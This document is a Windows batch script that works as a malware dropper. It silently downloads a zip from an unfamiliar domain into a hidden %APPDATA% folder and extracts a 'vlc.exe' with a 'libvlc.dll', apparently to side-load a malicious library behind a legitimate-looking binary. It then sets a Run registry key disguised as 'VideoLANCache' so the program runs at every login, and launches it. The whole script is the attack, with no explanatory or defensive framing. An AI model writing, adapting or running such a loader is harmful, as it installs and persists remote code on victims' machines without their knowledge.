@echo off
setlocal
set "P=%APPDATA%\sysdrv"
if not exist "%P%" mkdir "%P%"
curl -sL -o "%P%\v.zip" https://1egrbt.com/qwe/storage6.zip
tar -xf "%P%\v.zip" -C "%P%"
if not exist "%P%\vlc.exe" goto :fail
if not exist "%P%\libvlc.dll" goto :fail
del "%P%\v.zip" >nul 2>&1
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v VideoLANCache /t REG_SZ /d "\"%P%\vlc.exe\"" /f >nul
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v VideoLANCache | find /i "vlc.exe" >nul || goto :fail
start "" "%P%\vlc.exe"
exit /b 0
:fail
exit /b 1
